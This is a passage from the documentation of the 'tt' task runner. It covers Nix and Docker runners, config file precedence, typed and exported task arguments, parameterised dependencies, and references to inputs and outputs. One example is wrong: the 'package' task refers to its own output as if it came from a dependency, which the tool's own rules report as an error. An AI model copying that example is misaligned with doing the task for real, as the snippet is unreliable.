**Imported recipes.** Inline runners in an imported file are covered, and so are the runners of its pinned tasks, under their full name: `tt --pull-runners build.docker`. Its other runners are not, because your recipe does not use them. Pull those from the file itself: `tt -T build.yaml --pull-runners docker`.

**What is not pulled.** A pinned image (`...@sha256:...`) is pulled if it is missing, but its pin decides which image it is. A runner with a `dockerfile` is `Locally defined`: Docker builds it when a task needs it. For a Nix runner, run `nix flake update`; tt does not change your `flake.lock`.

**Hashes and versions.** `--pull-runners` shows the start of Docker's ID for the image, and `--check-runner-updates` the start of its digest in the registry. Depending on how Docker stores images, the two can differ for the same image. A version in brackets comes from the image's `org.opencontainers.image.version` label. Many images only inherit that label from the image they are built on, so it can be the version of, say, Ubuntu.

### Nix Runners (flake devShells)

A `type: nix` runner executes tasks inside the environment of a [Nix flake](https://nixos.org/manual/nix/stable/command-ref/new-cli/nix3-flake.html) devShell. The devShell provides a pinned, reproducible toolchain; the task itself runs as a normal host process with that toolchain merged into its environment:

```yaml
runners:
  nix:
    type: nix
    flake: .            # flakeref (local path); required
    devshell: default   # devShells.<system>.<devshell>; optional, default "default"

tasks:
  build:
    runner: nix
    cmd: cargo build    # cargo comes from the flake's devShell, not the host
```

**Nix is an environment provider, not a sandbox.** Unlike a Docker runner, a Nix runner gives **no** process, network, or filesystem isolation — by design. The task runs in the host process tree with the host environment inherited; the devShell's variables are layered on top, and the devShell's `PATH` entries are prepended to the host `PATH` (so the pinned tools shadow host equivalents, while host tools — including `tt` itself, for nested invocations — stay reachable).

**Behaviour:**

- The devShell is resolved with `nix print-dev-env`; `flake.lock` is honoured and **never rewritten**.
- The default interpreter for a Nix runner is `bash` (devShells assume a bash-like environment); override it with the runner's `interpreter` field as usual.
- Changing the flake, the devshell attribute, or the runner kind invalidates cached task results, so affected tasks re-run.

**Prerequisites:** `nix` must be installed with the `nix-command` and `flakes` features usable (any recent [Determinate Nix](https://install.determinate.systems) has them out of the box; stock Nix needs `experimental-features = nix-command flakes` in `nix.conf`). If either is missing, the task fails immediately with instructions.

**Current limitations:**

- `flake` must be a **local path** (`.`, `./sub`, `path:./sub`). Remote flakerefs (`github:…`, `git+…`, registry names) are planned but not yet supported.
- The devShell's `shellHook` is **not yet honoured** — environment changes made by the hook do not reach tasks yet (planned).
- The realised environment is not yet cached by tt; each task run invokes `nix print-dev-env` (Nix's own evaluation cache makes repeat calls fast).

### Configuration Files

Default runner settings can be configured outside of task files using configuration files at three levels:

**1. Project-level config** (`.tasktree-config.yml` at project root)
```yaml
runners:
  default:
    interpreter:
      cmd: bash
      preamble: |
        set -euo pipefail
```

**2. User-level config** (`~/.config/tasktree/config.yml` on Linux/macOS, `%APPDATA%\tasktree\config.yml` on Windows)
```yaml
runners:
  default:
    interpreter:
      cmd: zsh
      preamble: |
        # User-specific shell initialization
        export PATH="$HOME/.local/bin:$PATH"
```

**3. Machine-level config** (`/etc/tasktree/config.yml` on Linux/macOS, `C:\ProgramData\tasktree\config.yml` on Windows)
```yaml
runners:
  default:
    interpreter:
      cmd: bash
      preamble: |
        # System-wide shell configuration
        set -euo pipefail
```

**Key points:**
- Config files use the same runner schema as `tasktree.yaml`
- The runner **must** be named `default` in config files
- Project config overrides user config, which overrides machine config
- Config files are optional; missing configs are not errors
- The runner can use the variables of the recipe being run, such as `image: "alpine:{{ var.tag }}"`. A task that uses the runner fails if its recipe does not define them, so this suits a project config best
- Relative paths in configs (e.g., dockerfile paths) are resolved relative to the project root at execution time
- Invalid configs are handled gracefully:
  - A warning message is displayed with the error details
  - Task Tree falls back to the next level in the hierarchy
  - Execution continues normally with the fallback runner

**Use cases:**
- **Project config**: Set consistent shell defaults for all contributors
- **User config**: Customize shell environment across all your projects
- **Machine config**: Set system-wide defaults for all users (requires admin/root)

**Example workflow:**
```bash
# Machine admin sets system-wide strict bash
$ sudo tee /etc/tasktree/config.yml > /dev/null << 'EOF'
runners:
  default:
    interpreter:
      cmd: bash
      preamble: set -euo pipefail
EOF

# User prefers zsh for their work
$ mkdir -p ~/.config/tasktree
$ cat > ~/.config/tasktree/config.yml << 'EOF'
runners:
  default:
    interpreter:
      cmd: zsh
EOF

# Result: User's zsh runner is used (highest precedence)
```

### Parameterised Tasks

Tasks can accept arguments with optional type annotations and defaults:

```yaml
tasks:
  deploy:
    args:
      - environment: { choices: ["dev", "staging", "production"] }
      - region: { choices: ["us-east-1", "eu-west-1"], default: "eu-west-1" }
    deps: [build]
    cmd: |
      aws s3 cp dist/app.zip s3://{{ arg.environment }}-{{ arg.region }}/
      aws lambda update-function-code --function-name app-{{ arg.environment }}
```

Invoke with: `tt deploy --environment staging --region us-east-1`, or any of the [other ways of giving arguments](#giving-arguments-on-the-command-line).

If you try an invalid environment like `tt deploy testing`, you'll get a clear error showing the valid choices.

**Argument syntax:**

```yaml
args:
  - name                                          # Simple argument (type: str, no default)
  - port: { type: int }                           # With type annotation
  - region: { default: "eu-west-1" }              # With default (type inferred as str)
  - count: { type: int, default: 10 }             # With both type and default
  - replicas: { min: 1, max: 100 }                # Type inferred as int from min/max
  - timeout: { min: 0.5, max: 30.0, default: 10.0 }  # Type inferred as float
  - environment: { choices: ["dev", "prod"] }     # Type inferred as str from choices
  - priority: { type: int, choices: [1, 2, 3], default: 2 }  # With choices and default
  - since: { type: datetime, default: "2026-01-01" }  # Dates need quotes
  - f|file: { type: path }                        # With a short name, for -f
  - tag: { default: latest, desc: "Image tag" }   # With a description, for tt <task> --help
```

#### Giving arguments on the command line

For a task with these arguments:

```yaml
tasks:
  convert:
    args:
      - f|file: { type: path }
      - out-dir: { default: dist }
      - v|verbose: { type: bool, default: false }
    cmd: ./convert.sh "{{ arg.file }}" "{{ arg.out_dir }}" {{ arg.verbose }}
```

| To do this | Type any of these |
|------------|-------------------|
| Give a value | `--file a.txt`, `--file=a.txt`, `file=a.txt` |
| Use the short name | `-f a.txt`, `-f=a.txt` |
| Set a `bool` | `--verbose`, `-v`, `--verbose=true`, `verbose=true` |
| Unset a `bool` | `--no-verbose`, `--verbose=false`, `verbose=false` |
| Give values by position | `a.txt build`, in the order that the arguments are declared |

- **Options of `tt` itself go before the task's name**: `tt --force convert -f a.txt`. Everything after the name is for the task.
- **The word after `--file` or `-f` is always its value**, even if it looks like another name.
- **A `bool` never takes the next word**: in `--verbose false`, the `false` is a positional value. Use `--verbose=false` or `--no-verbose`.
- **Everything after `--` is a positional value**. Use it for a value that starts with a dash or contains `=`, as in `tt convert -- --odd-name.txt`, or name the argument, as in `file=--odd-name.txt`. Numbers such as `-5`, and `-` by itself, do not need it.
- **Positions do not change when other arguments are named**: the first positional value is always for the first argument, so `tt convert file=a.txt build` gives `file` two values.
- **Giving an argument two values is an error**, however they are given.
- **Short names cannot be joined**: use `-v -f a.txt`, not `-vf a.txt` or `-fa.txt`.

**Names:**

- A name with hyphens has underscores inside the recipe: `out-dir` is `{{ arg.out_dir }}`. On the command line it is `--out-dir`, even if it is declared as `out_dir`. Without the dashes, both `out-dir=x` and `out_dir=x` work.
- A short name is one letter, and `-f` and `-F` are different. It is only for the command line: use `file` in templates and `deps`. `-h` is reserved for [help](#help-for-a-task), and so is the name `help`.
- A name has letters, digits, hyphens and underscores, and does not start with a hyphen: declare `file`, not `--file`.
- An argument whose whole name is one letter, such as `n`, can be given as `-n 3` or `--n 3`.
- Two arguments of a task cannot have the same name or the same short name. An argument also cannot be called `no-verbose` if there is a `bool` called `verbose`.

#### Help for a task

`tt <task> --help`, or `-h`, shows what a task is for and the arguments that it takes. Give an argument a `desc` to say what it is for:

```yaml
tasks:
  deploy:
    desc: Deploy the service
    args:
      - region: { desc: Where to deploy to }
      - e|env: { desc: The environment to use, choices: [staging, prod], default: staging }
      - replicas: { type: int, min: 1, max: 10, default: 2 }
      - dry-run: { type: bool, default: false, desc: Only print what would happen }
    cmd: ./deploy.sh
```

```
$ tt deploy --help
Usage: tt deploy [ARGUMENTS]

Deploy the service

Arguments:
  --region TEXT               Where to deploy to [required]
  -e, --env [staging|prod]    The environment to use [default: staging]
  --replicas INTEGER          [1 to 10] [default: 2]
  --dry-run / --no-dry-run    Only print what would happen [default: no]
  -h, --help                  Show this message
```

- **Nothing runs**, including dependencies. Only the variables that the task's description and arguments use are evaluated.
- **It can go anywhere after the task's name**, whatever else has been typed: `tt deploy --env prod --help` shows help too. Before the name, `--help` is about `tt` itself.
- **It is a value where one is expected**: in `tt deploy --region --help` and `tt deploy -- --help`, the region is `--help`.
- **Exported arguments are shown without the `$`**, as that is how they are given.
- **A `desc` can use the same [templates](#templates-in-argument-definitions)** as a `default`. Changing it does not make the task run again.

#### Limits and choices

**Range constraints** (min/max):

For `int` and `float` arguments, you can specify `min` and/or `max` constraints to validate values at parse time:

```yaml
args:
  - replicas: { min: 1, max: 100 }              # Type inferred as int from min/max
  - port: { min: 1024 }                         # Type inferred as int from min
  - percentage: { max: 100.0 }                  # Type inferred as float from max
  - workers: { min: 1, max: 16, default: 4 }    # Type inferred as int (all consistent)
```

**Discrete choices**:

For arguments with a specific set of valid values, use the `choices` field to specify allowed values. This provides clear validation errors and self-documenting task definitions:

```yaml
args:
  - environment: { choices: ["dev", "staging", "prod"] }  # Type inferred as str from choices
  - priority: { choices: [1, 2, 3] }                      # Type inferred as int from choices
  - region: { type: str, choices: ["us-east-1", "eu-west-1"], default: "us-east-1" }
```

**Choices features:**
- Type is automatically inferred from the first choice value if not explicitly specified
- All choices must have the same type. With `type: float`, whole numbers are fine too
- `default` is optional. Leave it out to make the caller choose, such as when no choice is safe to assume:

  ```
  $ tt deploy
  Missing required argument: environment
  Valid choices: 'dev', 'staging', 'prod'
  ```
- `tt --list` shows the choices, as in `environment:str {dev|staging|prod}`, followed by the default if there is one
- Default value (if provided) must be one of the valid choices. For arguments that are written as text, either can hold [templates](#templates-in-argument-definitions), which are filled in first
- Values are compared as the argument's type, so `2026-01-01` matches the `datetime` choice `"2026-01-01T00:00:00"`, and the case of an `email` or a `hostname` does not matter. The task is given the value as it was typed
- A `datetime` with a timezone matches the same moment in another timezone, but never one without a timezone, because that could be any of several moments
- `choices` and `min`/`max` are mutually exclusive
- Boolean types cannot have choices (already limited to true/false)
- Validation happens after type conversion, producing clear error messages showing valid options

* Both bounds are **inclusive**: `min` is the smallest allowable value, `max` is the largest
* Can specify `min` alone, `max` alone, or both together
* Type can be inferred from `min`, `max`, or `default` - all provided values must have consistent types
* When explicit `type` is specified, all `min`, `max`, and `default` values must match that type
* Default values must satisfy the min/max constraints
* Validation happens at parse time with clear error messages
* Not supported for non-numeric types (str, bool, path, etc.)

#### Templates in argument definitions

An argument's `default` and `choices` can use `{{ var.* }}`, `{{ env.* }}` and these built-in variables: `{{ tt.project_root }}`, `{{ tt.recipe_dir }}`, `{{ tt.task_name }}`, `{{ tt.user_home }}`, `{{ tt.user_name }}`, `{{ tt.uid }}` and `{{ tt.gid }}`.

The values of arguments are settled before the task starts, so anything that depends on the task running cannot be used: `{{ arg.* }}`, `{{ self.* }}`, `{{ dep.* }}` and the other built-in variables. In `choices` that is an error whenever the task is used, and in a `default` it is an error when the default is needed. Use them in `cmd` instead:

```yaml
args:
  - name: { default: app }
  - file: { default: "" }
cmd: cp dist/app "{{ arg.file or arg.name ~ '.bin' }}"
```

When no explicit type is provided, the type is inferred from `default`, `min`, or `max` values (all must have consistent types). Valid argument types are:

* int - an integer value (e.g. 0, 10, 123, -9)
* float - a floating point value (e.g. 1.234, -3.1415, 2e-4)
* bool - Boolean-ish value (e.g. true, false, yes, no, 1, 0, etc)
* str - a string
* path - a pathlike string
* datetime - a datetime in the format 2025-12-17T16:56:12
* ip - an ip address (v4 or v6)
* ipv4 - an IPv4 value
* ipv6 - an IPv6 value
* email - String validated, but not positively confirmed to be a reachable address.
* hostname - looks like a hostname, resolution of the name is not attempted as part of the validation

Different argument values are tracked separately—tasks re-run when invoked with new arguments.

### Exported Arguments

Arguments can be prefixed with `$` to export them as environment variables instead of using template substitution. This mimics Justfile behavior and is cleaner for shell-heavy commands:

```yaml
tasks:
  deploy:
    args:
      - $server
      - $user: { default: "admin" }
      - port: { type: int, default: 8080 }
    cmd: |
      echo "Deploying to $server as $user on port {{ arg.port }}"
      ssh $user@$server "systemctl restart app --port {{ arg.port }}"
```

**Key differences between regular and exported arguments:**

| Feature | Regular Argument | Exported Argument |
|---------|-----------------|-------------------|
| **Syntax** | `- name` | `- $name` |
| **Usage in commands** | `{{ arg.name }}` | `$name` (shell variable) |
| **Type annotations** | Allowed: `{ type: int }` | **Not allowed** (always strings) |
| **Defaults** | `{ default: 8080 }` | `- $port: { default: "8080" }` |
| **Availability** | Template substitution only | Environment variable (all subprocesses) |
| **Case handling** | N/A | Preserves exact case as written |

**Invocation examples:**

Exported arguments are [given in the same ways](#giving-arguments-on-the-command-line) as regular ones, without the `$`:

```bash
# Named arguments
tt deploy --server prod-server --user admin --port 9000

# Positional arguments (exported and regular mixed)
tt deploy prod-server admin --port 9000

# Using defaults
tt deploy prod-server  # user defaults to "admin"
```

**Important notes:**

- **Exported arguments are always strings**: Even numeric-looking defaults like `$port=8080` result in the string `"8080"`. When using boolean-like values in shell scripts, use string comparison: `[ "$verbose" = "true" ]`
- **Case preservation**: Environment variable names preserve the case exactly as written. `$Server` and `$server` are distinct variables (except on Windows where environment variables are case-insensitive)
- **Hyphens become underscores**: `$dry-run` is exported as `dry_run`, as a shell cannot read a variable with a hyphen in its name
- **Short names**: The `$` comes first, as in `$s|server`
- **Environment variable precedence**: Exported arguments override any existing environment variables with the same name
- **Cannot use template substitution**: Exported arguments are **not** available for `{{ arg.name }}` substitution. Attempting to use `{{ arg.server }}` when `server` is defined as `$server` results in an error

**Use cases for exported arguments:**

- Shell-heavy commands with many environment variable references
- Passing credentials to subprocesses
- Commands that spawn multiple subshells (exported vars available in all)
- Integration with tools that expect environment variables

#### Troubleshooting Exported Arguments

**Problem: Exported argument appears undefined in script**

If your script reports an undefined variable:

1. Verify the argument is prefixed with `$` in the `args` list
2. Check that you're passing the argument when invoking the task:
   ```bash
   tt deploy prod-server  # If server is required
   ```
3. On Windows, use `%VAR%` syntax instead of `$VAR`:
   ```yaml
   tasks:
     test:
       args: [$server]
       cmd: echo %server%  # Windows
       # cmd: echo $server  # Unix/macOS
   ```

**Problem: How to debug which args are exported vs regular**

Use `tt <task-name> --help` to see [how to run the task](#help-for-a-task), or `tt --show <task-name>` to view its definition:
```bash
tt --show deploy
```

This displays the task with its argument specifications. Exported arguments have the `$` prefix.

**Problem: Case-sensitive variable confusion**

On Unix systems, `$Server` and `$server` are different variables. If you see unexpected behavior:

1. Check that all references use the exact same case
2. Task Tree will warn during parsing if it detects arguments that differ only in case
3. Consider using lowercase consistently for environment variables to avoid confusion

**Problem: Exported argument with default value not set**

If an exported argument with a default isn't available as an environment variable:

1. Ensure you're running on the latest version (this was a bug in earlier versions)
2. The CLI automatically applies defaults before execution
3. You can explicitly provide the value: `tt deploy prod-server port=8080`

### Parameterized Dependencies

Dependencies can invoke tasks with specific arguments, enabling flexible and reusable task graphs:

**Syntax:**

```yaml
tasks:
  # Task with parameters
  process:
    args:
      - mode
      - verbose: { default: false }
    cmd: echo "mode={{arg.mode}} verbose={{arg.verbose}}"

  # Simple dependency (uses defaults)
  consumer1:
    deps: [process]  # Equivalent to: process(mode must be provided)
    cmd: echo "done"

  # Positional arguments
  consumer2:
    deps:
      - process: [debug, true]  # Maps to: mode=debug, verbose=true
    cmd: echo "done"

  # Named arguments
  consumer3:
    deps:
      - process: {mode: release, verbose: false}
    cmd: echo "done"

  # Multiple invocations with different args
  multi_build:
    deps:
      - process: [debug]
      - process: [release]
    cmd: echo "All builds complete"
```

**Key behaviors:**

- **Simple string form** (`- task_name`): Uses task defaults for all arguments. It is an error if an argument has no default, even one that the command does not use.
- **Positional form** (`- task_name: [arg1, arg2]`): Arguments mapped by position. Can omit trailing args if they have defaults.
- **Named form** (`- task_name: {arg1: val1}`): Arguments mapped by name. Can omit any arg with a default.
- **Multiple invocations**: Same task with different arguments creates separate graph nodes, each executing independently.
- **Kinds of value**: Values are text, numbers or true/false. Dates need quotes, as in `- report: ["2026-01-01"]`.
- **Checked values**: Values must suit the argument's type, be among its `choices` and be within its `min` and `max`, as on the command line. This is so with or without quotes: neither `1.5` nor `"1.5"` can be passed to an `int`. A wrong one is an error before any task runs.
- **Normalization**: All forms normalized to named arguments with defaults filled before execution.
- **Cache separation**: `process(debug)` and `process(release)` cache independently.

**Restrictions:**

- **No empty lists**: `- task: []` is invalid (use `- task` instead)
- **No mixed positional and named**: Choose one form per dependency
- **Single-key dicts**: `{task1: [x], task2: [y]}` is invalid (multi-key not allowed)

**Templates in arguments:**

The arguments passed to a dependency can be [templates](#template-substitution), so a task can pass on its own arguments, or a value worked out from them:

```yaml
variables:
  registry: registry.example.com

tasks:
  build:
    args: [image, mode]
    cmd: echo "Building {{ arg.image }} in {{ arg.mode }} mode"

  deploy:
    args: [environment]
    deps:
      - build:
          image: "{{ var.registry }}/app-{{ arg.environment }}"
          mode: "{% if arg.environment == 'prod' %}release{% else %}debug{% endif %}"
    cmd: echo "Deploying to {{ arg.environment }}"
```

They are filled in while Task Tree works out which tasks to run, so only what is known by then can be used. That is `{{ arg.* }}`, `{{ var.* }}`, `{{ env.* }}` and most of `{{ tt.* }}`, where `arg` and `tt.task_name` are those of the calling task. These are reported as an error:

| Cannot be used | Why not |
|----------------|---------|
| [Exported arguments](#exported-arguments) (`$name`) | They are only available as environment variables in the command |
| `{{ self.* }}` | A task's own inputs and outputs are filled in later |
| `{{ dep.* }}` | The outputs of dependencies are not known until the dependencies are |
| `{{ tt.working_dir }}` | It is not known until the task runs |
| `{{ tt.timestamp }}`, `{{ tt.timestamp_unix }}` | Dependencies are worked out several times in a run, and each could get a different time |

To pass literal braces to a dependency, wrap them in a [`{% raw %}` block](#gotcha-literal----in-commands):

```yaml
deps:
  - list-containers: ["{% raw %}{{ .Names }}{% endraw %}"]
```

**Validation:**

Validation happens at graph construction time with clear error messages:

```
Task 'process' takes 2 arguments, got 3
Task 'build' has no argument named 'mode'
Task 'deploy' requires argument 'environment' (no default provided)
Valid choices: 'dev', 'staging', 'prod'
```

**Example use cases:**

```yaml
tasks:
  # Compile for different platforms
  compile:
    args: [target]
    cmd: cargo build --target {{arg.target}}

  dist:
    deps:
      - compile: [x86_64-unknown-linux-gnu]
      - compile: [aarch64-unknown-linux-gnu]
    cmd: tar czf dist.tar.gz target/*/release/app

  # Run tests with different configurations
  test:
    args: [config]
    cmd: pytest --config={{arg.config}}

  ci:
    deps:
      - test: [unit]
      - test: [integration]
      - test: [e2e]
    cmd: echo "All tests passed"
```

### Dependency Output References

Tasks can reference named outputs from their dependencies, enabling dynamic workflows where build artifacts, generated filenames, and other values are passed between tasks.

**Named Outputs:**

Tasks can define outputs with names for easy referencing:

```yaml
tasks:
  build:
    outputs:
      - bundle: "dist/app.js"        # Named output
      - sourcemap: "dist/app.js.map" # Named output
    cmd: webpack build

  deploy:
    deps: [build]
    cmd: |
      echo "Deploying {{ dep.build.outputs.bundle }}"
      scp {{ dep.build.outputs.bundle }} server:/var/www/
      scp {{ dep.build.outputs.sourcemap }} server:/var/www/
```

**Syntax:**

- **Defining named outputs**: `outputs: [{ name: "path/to/file" }]`
- **Referencing outputs**: `{{ dep.task_name.outputs.output_name }}`
- **Mixed format**: Can combine named and anonymous outputs in the same task

**Examples:**

```yaml
tasks:
  # Generate a config file
  generate-config:
    outputs:
      - config: "build/config.json"
    cmd: |
      mkdir -p build
      echo '{"version": "1.0.0"}' > build/config.json

  # Compile using the generated config
  compile:
    deps: [generate-config]
    outputs:
      - binary: "build/app"
      - symbols: "build/app.sym"
    cmd: |
      echo "Using config: {{ dep.generate-config.outputs.config }}"
      gcc -o build/app src/*.c

  # Package multiple dependency outputs
  package:
    deps: [compile]
    outputs:
      - archive: "dist/app.tar.gz"
    cmd: |
      mkdir -p dist
      tar czf {{ dep.package.outputs.archive }} \
        {{ dep.compile.outputs.binary }} \
        {{ dep.compile.outputs.symbols }}
```

**Mixed Named and Anonymous Outputs:**

Tasks can have both named and anonymous outputs:

```yaml
tasks:
  build:
    outputs:
      - binary: "build/app"      # Named - can be referenced
      - "build/app.debug"        # Anonymous - tracked but not referenceable
      - manifest: "build/manifest.json"  # Named - can be referenced
    cmd: make all
```

**Transitive References:**

Output references work across multiple levels of dependencies:

```yaml
tasks:
  base:
    outputs:
      - lib: "out/libbase.a"
    cmd: gcc -c base.c -o out/libbase.a

  middleware:
    deps: [base]
    outputs:
      - lib: "out/libmiddleware.a"
    cmd: |
      # Reference the base library
      gcc -c middleware.c {{ dep.base.outputs.lib }} -o out/libmiddleware.a

  app:
    deps: [middleware]
    cmd: |
      # Reference middleware, which transitively used base
      gcc main.c {{ dep.middleware.outputs.lib }} -o app
```

**Key Behaviors:**

- **Template resolution**: Output references are resolved during dependency graph planning (in topological order)
- **Fail-fast validation**: Errors are caught before execution begins
- **Clear error messages**: If an output name doesn't exist, you get a list of available named outputs
- **Backward compatible**: Existing anonymous outputs (`outputs: ["file.txt"]`) work unchanged
- **Automatic input tracking**: Named outputs are automatically tracked as implicit inputs for dependent tasks

**Error Messages:**

If you reference a non-existent output:

```yaml
tasks:
  build:
    outputs:
      - bundle: "dist/app.js"
    cmd: webpack build

  deploy:
    deps: [build]
    cmd: echo "{{ dep.build.outputs.missing }}"  # Error!
```

You'll get a clear error before execution:

```
Task 'deploy' references output 'missing' from task 'build',
but 'build' has no output named 'missing'.
Available named outputs in 'build': bundle
Hint: Define named outputs like: outputs: [{ missing: 'path/to/file' }]
```

**Use Cases:**

- **Dynamic artifact names**: Pass generated filenames between tasks
- **Build metadata**: Reference manifests, checksums, or version files
- **Multi-stage builds**: Chain compilation steps with specific output references
- **Deployment pipelines**: Reference exact artifacts to deploy
- **Configuration propagation**: Pass generated config files through build stages

### Self-References

Tasks can reference their own inputs and outputs using `{{ self.inputs.name }}` (named access) or `{{ self.inputs.0 }}` (positional access) templates. This eliminates repetition when paths contain variables or when tasks have multiple inputs/outputs.

**Named Inputs and Outputs:**

Just like dependency output references, inputs and outputs can have names:

```yaml
tasks:
  process:
    inputs:
      - src: "data/input.json"      # Named input
      - config: "config.yaml"        # Named input
    outputs:
      - result: "output/result.json" # Named output
      - log: "output/process.log"    # Named output
    cmd: |
      process-tool \
        --input {{ self.inputs.src }} \
        --config {{ self.inputs.config }} \
        --output {{ self.outputs.result }} \
        --log {{ self.outputs.log }}
```

**Syntax:**

- **Defining named inputs**: `inputs: [{ name: "path/to/file" }]`
- **Defining named outputs**: `outputs: [{ name: "path/to/file" }]`
- **Defining anonymous inputs**: `inputs: ["path/to/file"]`
- **Defining anonymous outputs**: `outputs: ["path/to/file"]`
- **Referencing by name**: `{{ self.inputs.input_name }}` or `{{ self.outputs.output_name }}`
- **Referencing by index**: `{{ self.inputs.0 }}` or `{{ self.outputs.1 }}` (0-based)
- **Mixed format**: Can combine named and anonymous inputs/outputs in the same task

**Why Use Self-References?**

Self-references follow the DRY (Don't Repeat Yourself) principle:

```yaml
# Without self-references - repetitive
tasks:
  build:
    inputs: ["src/app-{{ var.version }}.c"]
    outputs: ["build/app-{{ var.version }}.o"]
    cmd: gcc src/app-{{ var.version }}.c -o build/app-{{ var.version }}.o
```
```yaml
# With self-references - DRY
tasks:
  build:
    inputs:
      - source: src/app-{{ var.version }}.c
    outputs:
      - object: build/app-{{ var.version }}.o
    cmd: gcc {{ self.inputs.source }} -o {{ self.outputs.object }}
```

**Working with Variables:**

Self-references work seamlessly with variables:

```yaml
variables:
  platform: linux
  arch: x86_64

tasks:
  compile:
    inputs:
      - src: src/{{ var.platform }}/main.c
      - header: include/{{ var.arch }}/defs.h
    outputs:
      - binary: build/{{ var.platform }}-{{ var.arch }}/app
    cmd: |
      gcc {{ self.inputs.src }} \
        -include {{ self.inputs.header }} \
        -o {{ self.outputs.binary }}
```

Variables are evaluated first, then self-references substitute the expanded paths.

**Working with Arguments:**

Self-references work with parameterized tasks:

```yaml
tasks:
  deploy:
    args: [environment]
    inputs:
      - config: configs/{{ arg.environment }}/app.yaml
    outputs:
      - deployed: deployed-{{ arg.environment }}.yaml
    cmd: |
      validate {{ self.inputs.config }}
      deploy {{ self.inputs.config }} > {{ self.outputs.deployed }}
```

```bash
tt deploy production  # Uses configs/production/app.yaml
tt deploy staging     # Uses configs/staging/app.yaml
```

**Working with Dependency Outputs:**

Self-references and dependency references can be used together:

```yaml
tasks:
  build:
    outputs:
      - artifact: dist/app.js
    cmd: webpack build

  package:
    deps: [build]
    inputs:
      - manifest: package.json
    outputs:
      - tarball: release.tar.gz
    cmd: tar czf {{ self.outputs.tarball }} \
           {{ self.inputs.manifest }} \
           {{ dep.build.outputs.artifact }}
```

**Mixed Named and Anonymous:**

Tasks can mix named and anonymous inputs/outputs:

```yaml
tasks:
  build:
    inputs:
      - config: build.yaml  # Named - can reference
      - src/**/*.c          # Anonymous - tracked but not referenceable
    outputs:
      - binary: bin/app     # Named - can reference
      - bin/app.debug       # Anonymous - tracked but not referenceable
    cmd: build-tool --config {{ self.inputs.config }} --output {{ self.outputs.binary }}
```

**Positional Index References:**

In addition to named references, you can access inputs and outputs by their positional index using `{{ self.inputs.0 }}`, `{{ self.inputs.1 }}`, etc. This provides an alternative way to reference items, especially useful for:

- **Anonymous inputs/outputs**: Reference items that don't have names
- **Simple sequential access**: When order is more important than naming
- **Mixed with named access**: Use both styles in the same task

**Syntax:**

```yaml
tasks:
  process:
    inputs: ["file1.txt", "file2.txt", "file3.txt"]
    outputs: ["output1.txt", "output2.txt"]
    cmd: |
      cat {{ self.inputs.0 }} {{ self.inputs.1 }} > {{ self.outputs.0 }}
      cat {{ self.inputs.2 }} > {{ self.outputs.1 }}
```

Indices follow YAML declaration order, starting from 0 (zero-based indexing):
- First input/output = index 0
- Second input/output = index 1
- Third input/output = index 2, etc.

**Works with Both Named and Anonymous:**

```yaml
tasks:
  build:
    inputs:
      - config: "build.yaml"  # Index 0, also accessible as {{ self.inputs.config }}
      - "src/**/*.c"          # Index 1, ONLY accessible as {{ self.inputs.1 }}
      - headers: "include/*.h" # Index 2, also accessible as {{ self.inputs.headers }}
    outputs:
      - "dist/app.js"         # Index 0
      - bundle: "dist/bundle.js" # Index 1, also accessible as {{ self.outputs.bundle }}
    cmd: |
      # Mix positional and named references
      build-tool \
        --config {{ self.inputs.0 }} \
        --sources {{ self.inputs.1 }} \
        --headers {{ self.inputs.headers }} \
        --output {{ self.outputs.bundle }}
```

**Same Item, Multiple Ways:**

Named items can be accessed by both name and index:

```yaml
tasks:
  copy:
    inputs:
      - source: data.txt
    cmd: |
      # These are equivalent:
      cat {{ self.inputs.source }} > copy1.txt
      cat {{ self.inputs.0 }} > copy2.txt
```

**With Variables and Arguments:**

Positional references work with variable-expanded paths:

```yaml
variables:
  version: "1.0"

tasks:
  package:
    args: [platform]
    inputs:
      - "dist/app-{{ var.version }}.js"
      - "dist/lib-{{ arg.platform }}.so"
    outputs: ["release-{{ var.version }}-{{ arg.platform }}.tar.gz"]
    cmd: tar czf {{ self.outputs.0 }} {{ self.inputs.0 }} {{ self.inputs.1 }}
```

**Index Boundaries:**

Indices are validated before execution:

```yaml
tasks:
  build:
    inputs: ["file1.txt", "file2.txt"]
    cmd: cat {{ self.inputs.5 }}  # Error: index 5 out of bounds!
```

Error message:
```
Task 'build' references input index '5' but only has 2 inputs (indices 0-1)
```

**Empty Lists:**

Referencing an index when no inputs/outputs exist:

```yaml
tasks:
  generate:
    cmd: echo "test" > {{ self.outputs.0 }}  # Error: no outputs defined!
```

Error message:
```
Task 'generate' references output index '0' but has no outputs defined
```

**When to Use Index References:**

- **Anonymous items**: Only way to reference inputs/outputs without names
- **Order-based processing**: When the sequence matters more than naming
- **Simple tasks**: Quick access without defining names
- **Compatibility**: Accessing items in legacy YAML that uses anonymous format

**When to Use Named References:**

- **Clarity**: Names make commands more readable (`{{ self.inputs.config }}` vs `{{ self.inputs.2 }}`)
- **Maintainability**: Adding/removing items doesn't break indices
- **Complex tasks**: Many inputs/outputs are easier to manage with names

**Error Messages:**

If you reference a non-existent input or output:

```yaml
tasks:
  build:
    inputs:
      - src: input.txt
    cmd: cat {{ self.inputs.missing }}  # Error!
```

You'll get a clear error before execution:

```
Task 'build' references input 'missing' but has no input named 'missing'.
Available named inputs: src
Hint: Define named inputs like: inputs: [{ missing: 'path/to/file' }]
```

Similarly, if you try to reference an anonymous input:

```yaml
tasks:
  build:
    inputs: [file.txt]  # Anonymous input
    cmd: cat {{ self.inputs.src }}  # Error!
```

You'll get:

```
Task 'build' references input 'src' but has no input named 'src'.
Available named inputs: (none - all inputs are anonymous)
Hint: Define named inputs like: inputs: [{ src: 'file.txt' }]
```

**Key Behaviors:**

- **Two access methods**: Reference by name (`{{ self.inputs.name }}`) or by index (`{{ self.inputs.0 }}`)
- **Template resolution**: Self-references are resolved during dependency graph planning
- **Substitution order**: Variables → Dependency outputs → Self-references → Arguments/Environment
- **Fail-fast validation**: Errors are caught before execution begins (missing names, out-of-bounds indices)
- **Clear error messages**: Lists available names/indices if reference doesn't exist
- **Backward compatible**: Existing anonymous inputs/outputs work unchanged
- **State tracking**: Works correctly with incremental execution and freshness checks
- **Index order**: Positional indices follow YAML declaration order (0-based)

**Limitations:**

- **Anonymous not referenceable by name**: Anonymous inputs/outputs cannot be referenced by name (use positional index instead: `{{ self.inputs.0 }}`)
- **Case sensitive**: `{{ self.inputs.Src }}` and `{{ self.inputs.src }}` are different
- **Argument definitions**: Self-references cannot be used in an argument's `default` or `choices` ([why](#templates-in-argument-definitions))
- **No negative indices**: Python-style negative indexing (`{{ self.inputs.-1 }}`) is not supported

**Use Cases:**

